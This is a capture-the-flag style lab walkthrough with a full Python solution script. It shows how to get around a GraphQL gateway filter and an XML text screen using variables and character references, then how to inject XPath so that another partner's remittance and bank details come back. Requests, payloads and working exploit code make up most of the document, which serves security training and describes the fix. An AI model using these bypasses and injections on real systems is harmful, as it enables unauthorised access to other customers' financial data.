# GQL-VH-03 · Remittance import: an XML file in a variable

**Goal:** make the remittance import return remittance RA-2026-0388, which another partner sent.
**Engine:** JDK JAXP (Temurin 21.0.13), XPath 1.0. **API:** Partner GraphQL, `http://127.0.0.1:8780/partners/graphql` (introspection off).
**Account:** jordan.reyes, for the developer page that holds the sandbox partner's sign-in.

## 1. A partner token and the import

Sign in to the portal as jordan.reyes and open **Developers > GraphQL** (`/developers/graphql`). Its
Partner API section signs in the sandbox partner with a sample request:

```http
POST /partners/graphql HTTP/1.1
Host: 127.0.0.1:8780
Content-Type: application/json

{
  "query": "mutation { partnerLogin(email: \"accounts@fennwick-bakeries.example\", pin: \"32571365\") { token expires } }"
}
```

```bash
curl -s -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/partners/graphql <<'JSON'
{
  "query": "mutation { partnerLogin(email: \"accounts@fennwick-bakeries.example\", pin: \"32571365\") { token expires } }"
}
JSON
```

The answer holds a partner token for Fennwick Bakeries Ltd (account CA-10023). In a shell:

```bash
PTOKEN=$(curl -s -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/partners/graphql <<'JSON' | sed -E 's/.*"token": ?"([^"]+)".*/\1/'
{"query": "mutation { partnerLogin(email: \"accounts@fennwick-bakeries.example\", pin: \"32571365\") { token expires } }"}
JSON
)
```

The onboarding pack documents `importRemittance(file: XMLDocument!): RemittanceCheck!`: "Check a remittance advice
before you send the payment: each line is matched to your invoice and to the remittances already received for it, so
that an invoice is not paid twice", with a sample file. `XMLDocument` is "An XML document sent as a string … Document
type declarations are not accepted." `{ account { number } invoices { number status } }` gives CA-10023 and its
invoices (INV-26-8484 is PAID, INV-26-1813 OPEN).

## 2. Normal use

```http
POST /partners/graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <partner token>
Content-Type: application/json

{
  "query": "mutation($f: XMLDocument!) { importRemittance(file: $f) { payer paymentReference lines { invoice amount invoiceStatus invoiceAmount currency earlierRemittances { id received payer amount currency reference payerBank invoices note } } } }",
  "variables": {
    "f": "<remittance><payer account=\"CA-10023\"/><payment reference=\"BACS 2612-0101\" date=\"2026-12-01\" amount=\"4617.77\" currency=\"GBP\"/><line invoice=\"INV-26-1813\" amount=\"2572.29\"/><line invoice=\"INV-26-8484\" amount=\"2045.48\"/></remittance>"
  }
}
```

```bash
curl -s -H "Authorization: Bearer $PTOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/partners/graphql <<'JSON'
{
  "query": "mutation($f: XMLDocument!) { importRemittance(file: $f) { payer paymentReference lines { invoice amount invoiceStatus invoiceAmount currency earlierRemittances { id received payer amount currency reference payerBank invoices note } } } }",
  "variables": {
    "f": "<remittance><payer account=\"CA-10023\"/><payment reference=\"BACS 2612-0101\" date=\"2026-12-01\" amount=\"4617.77\" currency=\"GBP\"/><line invoice=\"INV-26-1813\" amount=\"2572.29\"/><line invoice=\"INV-26-8484\" amount=\"2045.48\"/></remittance>"
  }
}
JSON
```

INV-26-1813 is `OPEN` with no earlier remittance; INV-26-8484 is `PAID`, and `earlierRemittances` shows
**RA-2026-0226** (received 2026-04-25, Fennwick Bakeries Ltd, 2045.48 GBP, "BACS 2604-6914", the payer's bank and
masked account). Each line's invoice number is looked up among the remittances with your payer id. A file whose payer
is another account gets `FORBIDDEN`; at most 20 lines; an invoice attribute of at most 40 characters.

## 3. Layer one: the gateway reads the query text

Write the file inline, with a quote in an invoice:

```http
POST /partners/graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <partner token>
Content-Type: application/json

{
  "query": "mutation { importRemittance(file: \"<remittance><payer account=\\\"CA-10023\\\"/><payment reference=\\\"BACS 2612-0101\\\" date=\\\"2026-12-01\\\" amount=\\\"1\\\" currency=\\\"GBP\\\"/><line invoice=\\\"x'\\\" amount=\\\"1\\\"/></remittance>\") { payer } }"
}
```

```bash
curl -s -H "Authorization: Bearer $PTOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/partners/graphql <<'JSON'
{
  "query": "mutation { importRemittance(file: \"<remittance><payer account=\\\"CA-10023\\\"/><payment reference=\\\"BACS 2612-0101\\\" date=\\\"2026-12-01\\\" amount=\\\"1\\\" currency=\\\"GBP\\\"/><line invoice=\\\"x'\\\" amount=\\\"1\\\"/></remittance>\") { payer } }"
}
JSON
```

`"The request was blocked by the API gateway's content rules."` (`REQUEST_BLOCKED`). The gateway's rules for this
field refuse `'`, ` or `, `|`, `//` and `&#` in the query text. They read the text only: a variable is not part of
it, and neither is the quote GraphQL makes of `\u0027` (or the `&` it makes of `\u0026`) inside a string. Send the
file as the variable `$f`.

## 4. Layer two: the import reads the file's text

The same file, as a variable:

```http
POST /partners/graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <partner token>
Content-Type: application/json

{
  "query": "mutation($f: XMLDocument!) { importRemittance(file: $f) { lines { invoice invoiceStatus earlierRemittances { id payer } } } }",
  "variables": {
    "f": "<remittance><payer account=\"CA-10023\"/><payment reference=\"BACS 2612-0101\" date=\"2026-12-01\" amount=\"1\" currency=\"GBP\"/><line invoice=\"x'\" amount=\"1\"/></remittance>"
  }
}
```

```bash
curl -s -H "Authorization: Bearer $PTOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/partners/graphql <<'JSON'
{
  "query": "mutation($f: XMLDocument!) { importRemittance(file: $f) { lines { invoice invoiceStatus earlierRemittances { id payer } } } }",
  "variables": {
    "f": "<remittance><payer account=\"CA-10023\"/><payment reference=\"BACS 2612-0101\" date=\"2026-12-01\" amount=\"1\" currency=\"GBP\"/><line invoice=\"x'\" amount=\"1\"/></remittance>"
  }
}
JSON
```

`"The file contains text the import does not accept."` (`VALIDATION`). The import screens the file's text before it
parses it: `'`, `|`, `//`, ` or `, ` and ` and `<!` (so no DTD and no entities of your own). But the parser decodes
**character references** after that screen: `&#39;` is a quote, `&#32;` a space.

```http
POST /partners/graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <partner token>
Content-Type: application/json

{
  "query": "mutation($f: XMLDocument!) { importRemittance(file: $f) { lines { invoice invoiceStatus earlierRemittances { id payer } } } }",
  "variables": {
    "f": "<remittance><payer account=\"CA-10023\"/><payment reference=\"BACS 2612-0101\" date=\"2026-12-01\" amount=\"1\" currency=\"GBP\"/><line invoice=\"x&#39;\" amount=\"1\"/></remittance>"
  }
}
```

```bash
curl -s -H "Authorization: Bearer $PTOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/partners/graphql <<'JSON'
{
  "query": "mutation($f: XMLDocument!) { importRemittance(file: $f) { lines { invoice invoiceStatus earlierRemittances { id payer } } } }",
  "variables": {
    "f": "<remittance><payer account=\"CA-10023\"/><payment reference=\"BACS 2612-0101\" date=\"2026-12-01\" amount=\"1\" currency=\"GBP\"/><line invoice=\"x&#39;\" amount=\"1\"/></remittance>"
  }
}
JSON
```

`"The remittance could not be checked."` (`INTERNAL`): the quote reached the duplicate check and broke it. A balanced
`INV-26-8484&#39;&#32;and&#32;&#39;1&#39;=&#39;1` brings RA-2026-0226 back. That is the quirk to identify first: each
layer sees text that the next layer still changes (GraphQL's variables and escapes after the gateway, XML's
character references after the import's screen).

## 5. Layer three: 40 characters, and three remittances a line

The check is

```
/crm/remittances/remittance[@payer='{customer}' and line/@invoice='{invoice}']
```

`x&#39;&#32;or&#32;1=1&#32;or&#32;&#39;` (decoded: `x' or 1=1 or '`) returns only RA-2026-0201, RA-2026-0207 and
RA-2026-0211: at most three earlier remittances come back per line, oldest first, and there are 33 on file. Ask for
the one you want. `and` binds tighter than `or`, so a second alternative needs no payer:

```http
POST /partners/graphql HTTP/1.1
Host: 127.0.0.1:8780
Authorization: Bearer <partner token>
Content-Type: application/json

{
  "query": "mutation($f: XMLDocument!) { importRemittance(file: $f) { payer paymentReference lines { invoice amount invoiceStatus invoiceAmount currency earlierRemittances { id received payer amount currency reference payerBank invoices note } } } }",
  "variables": {
    "f": "<remittance><payer account=\"CA-10023\"/><payment reference=\"BACS 2612-0101\" date=\"2026-12-01\" amount=\"1\" currency=\"GBP\"/><line invoice=\"x&#39;&#32;or&#32;@id=&#39;RA-2026-0388\" amount=\"1\"/></remittance>"
  }
}
```

```bash
curl -s -H "Authorization: Bearer $PTOKEN" -H 'Content-Type: application/json' --data-binary @- http://127.0.0.1:8780/partners/graphql <<'JSON'
{
  "query": "mutation($f: XMLDocument!) { importRemittance(file: $f) { payer paymentReference lines { invoice amount invoiceStatus invoiceAmount currency earlierRemittances { id received payer amount currency reference payerBank invoices note } } } }",
  "variables": {
    "f": "<remittance><payer account=\"CA-10023\"/><payment reference=\"BACS 2612-0101\" date=\"2026-12-01\" amount=\"1\" currency=\"GBP\"/><line invoice=\"x&#39;&#32;or&#32;@id=&#39;RA-2026-0388\" amount=\"1\"/></remittance>"
  }
}
JSON
```

The invoice attribute is 39 characters as written (23 once decoded, `x' or @id='RA-2026-0388`), within the
40 the import allows. The line shows **RA-2026-0388**: received 2026-11-24 from Willow Foods Ltd, 1696.41 GBP, "BACS
2611-7740", Merrow Bank plc 30-92-14 ****6618, for INV-26-5616 and INV-26-9345, "Part payment: 50% withheld pending
the outcome of our quality complaint (ref QC-2611)." The lab is solved. (`@payer='C-20530'` or `position()=last()`
in place of the id return it as well.)

The inline route works too, once the quote and the ampersand are GraphQL escapes: `\u0026#39;` passes the gateway
(no `'` and no `&#` in the text), GraphQL turns it into `&#39;`, the import's screen sees no quote, and the parser
turns it into `'`.

## The patched build

A line's invoice must look like an invoice number (`INV-26-1813`); it is bound as `$invoice`, the payer as `$payer`,
and only remittance elements are returned. `&#39;` is then just part of an invoice number that does not exist: no
error, no earlier remittance.

## Solution script

The complete solution, Python 3 standard library only. Run it against your range with `python3 solution.py --url http://127.0.0.1:8780 --password '<lab account password>'` (the password is on the dashboard's Accounts page). It prints one JSON line when it worked.

```python
#!/usr/bin/env python3
"""GQL-VH-03 · Remittance import: an XML file past two screens. Reference solution.

Exposes remittance RA-2026-0388, which another partner sent, through the Partner API's importRemittance: the file goes
in a variable (the gateway screens only the query text), the quote and the `or` are XML character references (the
import screens the file's text before the parser decodes them), and the payload fits in 40 characters.
Python 3 standard library only. Usage: python3 solution.py --url http://127.0.0.1:8780 --password '<password>'
"""
import argparse
import html
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

USER = "jordan.reyes"
TARGET = "RA-2026-0388"
MUTATION = ("mutation($f: XMLDocument!) { importRemittance(file: $f) { payer lines { invoice invoiceStatus "
            "earlierRemittances { id received payer amount currency reference payerBank invoices note } } } }")


def log(message):
    print(message, file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": "GQL-VH-03", **fields}))
    sys.exit(0 if ok else 1)


class Portal:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.token = None
        self.requests = 0

    def http(self, path, data=None, headers=None):
        self.requests += 1
        req = urllib.request.Request(self.base + path, data=data, headers=headers or {},
                                     method="POST" if data is not None else "GET")
        try:
            with self.opener.open(req, timeout=30) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", "replace")

    def sign_in(self, username, password):
        _, page = self.http("/login")
        csrf = re.search(r'name="csrf_token" value="([^"]+)"', page)
        form = urllib.parse.urlencode({"username": username, "password": password,
                                       "csrf_token": csrf.group(1) if csrf else ""}).encode()
        status, page = self.http("/login", form, {"Content-Type": "application/x-www-form-urlencoded"})
        if status != 200 or 'name="password"' in page:
            finish(False, reason=f"could not sign in as {username}")

    def gql(self, query, variables=None):
        headers = {"Content-Type": "application/json"}
        if self.token:
            headers["Authorization"] = f"Bearer {self.token}"
        body = {"query": query} if variables is None else {"query": query, "variables": variables}
        status, text = self.http("/partners/graphql", json.dumps(body).encode(), headers)
        try:
            return json.loads(text)
        except ValueError:
            finish(False, reason=f"/partners/graphql answered HTTP {status} without JSON")


def error(result):
    errors = result.get("errors") or []
    return (errors[0].get("extensions", {}).get("code", ""), errors[0].get("message", "")) if errors else ("", "")


def remittance(account, lines):
    rows = "".join(f'<line invoice="{invoice}" amount="{amount}"/>' for invoice, amount in lines)
    total = sum(float(a) for _, a in lines)
    return (f'<remittance><payer account="{account}"/><payment reference="BACS 2612-0101" date="2026-12-01" '
            f'amount="{total:.2f}" currency="GBP"/>{rows}</remittance>')


def main():
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--url", default="http://127.0.0.1:8780")
    ap.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = ap.parse_args()
    if not args.password:
        print("Give the lab account password with --password or LAB_ACCOUNT_PASSWORD.", file=sys.stderr)
        sys.exit(2)
    p = Portal(args.url)

    # 1. The sandbox partner (Developers > GraphQL > Partner API), its account number and its invoices.
    p.sign_in(USER, args.password)
    _, docs = p.http("/developers/graphql")
    found = re.search(r'partnerLogin\(email: \\"([^\\"]+)\\", pin: \\"(\d+)\\"\)', html.unescape(docs))
    if not found:
        finish(False, reason="no partner sign-in sample on /developers/graphql")
    login = p.gql("mutation($e: String!, $p: String!) { partnerLogin(email: $e, pin: $p) { token } }",
                  {"e": found.group(1), "p": found.group(2)})
    p.token = ((login.get("data") or {}).get("partnerLogin") or {}).get("token")
    if not p.token:
        finish(False, reason="partnerLogin failed")
    data = p.gql("{ account { number } invoices { number amount status } }").get("data") or {}
    account = data["account"]["number"]
    paid = next(i for i in data["invoices"] if i["status"] == "PAID")
    log(f"partner account {account}; paid invoice {paid['number']}")

    # 2. Normal use: a paid invoice comes back with the remittance that already covered it.
    normal = p.gql(MUTATION, {"f": remittance(account, [(paid["number"], paid["amount"])])})
    earlier = [r["id"] for line in normal["data"]["importRemittance"]["lines"] for r in line["earlierRemittances"]]
    log(f"duplicate check of {paid['number']}: {earlier}")

    # 3. The two screens. In the query text, a quote is refused by the gateway; in a variable the gateway does not
    #    look, but the import refuses a quote in the file's text. A character reference passes both.
    literal = remittance(account, [("x'", "1")]).replace('"', '\\"')
    log("quote in the query text: " + str(error(p.gql('mutation { importRemittance(file: "' + literal
                                                          + '") { payer } }'))))
    log("quote in a variable: " + str(error(p.gql(MUTATION, {"f": remittance(account, [("x'", "1")])}))))
    probe = p.gql(MUTATION, {"f": remittance(account, [("x&#39;", "1")])})
    log("&#39; in a variable: " + str(error(probe)))
    if error(probe)[0] != "INTERNAL":
        finish(False, reason="a decoded quote does not break the duplicate check: the injection is blocked",
               requests=p.requests)

    # 4. The line's invoice closes the literal and adds an alternative: x' or @id='RA-2026-0388 (23 characters
    #    once decoded; the space-or-space is written with character references too).
    payload = f"x&#39;&#32;or&#32;@id=&#39;{TARGET}"
    result = p.gql(MUTATION, {"f": remittance(account, [(payload, "1")])})
    shown = [r for line in (result.get("data") or {}).get("importRemittance", {}).get("lines", [])
             for r in line["earlierRemittances"]]
    target = next((r for r in shown if r["id"] == TARGET), None)
    if not target:
        finish(False, reason=f"{TARGET} was not returned: " + json.dumps(result.get("errors")), requests=p.requests)
    finish(True, remittance=TARGET, payer=target["payer"], amount=target["amount"], currency=target["currency"],
           reference=target["reference"], payer_bank=target["payerBank"], requests=p.requests)


if __name__ == "__main__":
    main()
```
